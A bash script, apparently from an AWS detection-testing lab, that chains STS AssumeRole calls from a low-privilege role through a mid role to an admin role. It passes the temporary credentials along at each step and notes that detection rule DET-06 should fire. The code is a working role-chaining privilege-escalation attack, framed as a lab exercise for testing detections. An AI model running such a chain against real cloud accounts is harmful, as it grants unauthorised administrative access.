#!/usr/bin/env bash
# Attack 6: assume lab-role-low -> lab-role-mid -> lab-role-admin.
# Needs credentials for lab-dev in the active profile; the role ARNs are read from
# the account with the operator profile (LAB_OPERATOR_PROFILE, default $AWS_PROFILE).
set -euo pipefail
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
bash "$ROOT/scripts/safety_check.sh"

ACCOUNT="$(aws sts get-caller-identity --query Account --output text)"
assume() {
  local role_arn="$1" session="$2"
  aws sts assume-role \
    --role-arn "$role_arn" \
    --role-session-name "$session" \
    --query 'Credentials' --output json
}

low_json="$(assume "arn:aws:iam::${ACCOUNT}:role/lab-role-low" lab-chain-low)"
low_env="$(python3 -c 'import json,sys; c=json.load(sys.stdin); print(f"AWS_ACCESS_KEY_ID={c[\"AccessKeyId\"]}\nAWS_SECRET_ACCESS_KEY={c[\"SecretAccessKey\"]}\nAWS_SESSION_TOKEN={c[\"SessionToken\"]}")' <<<"$low_json")"

mid_json="$(env $low_env aws sts assume-role \
  --role-arn "arn:aws:iam::${ACCOUNT}:role/lab-role-mid" \
  --role-session-name lab-chain-mid --query 'Credentials' --output json)"
mid_env="$(python3 -c 'import json,sys; c=json.load(sys.stdin); print(f"AWS_ACCESS_KEY_ID={c[\"AccessKeyId\"]}\nAWS_SECRET_ACCESS_KEY={c[\"SecretAccessKey\"]}\nAWS_SESSION_TOKEN={c[\"SessionToken\"]}")' <<<"$mid_json")"

admin_json="$(env $mid_env aws sts assume-role \
  --role-arn "arn:aws:iam::${ACCOUNT}:role/lab-role-admin" \
  --role-session-name lab-chain-admin --query 'Credentials' --output json)"
admin_env="$(python3 -c 'import json,sys; c=json.load(sys.stdin); print(f"AWS_ACCESS_KEY_ID={c[\"AccessKeyId\"]}\nAWS_SECRET_ACCESS_KEY={c[\"SecretAccessKey\"]}\nAWS_SESSION_TOKEN={c[\"SessionToken\"]}")' <<<"$admin_json")"

echo "Chain result (lab-role-admin session):"
env $admin_env aws sts get-caller-identity
echo "The two AssumeRole calls by assumed-role sessions -> DET-06."
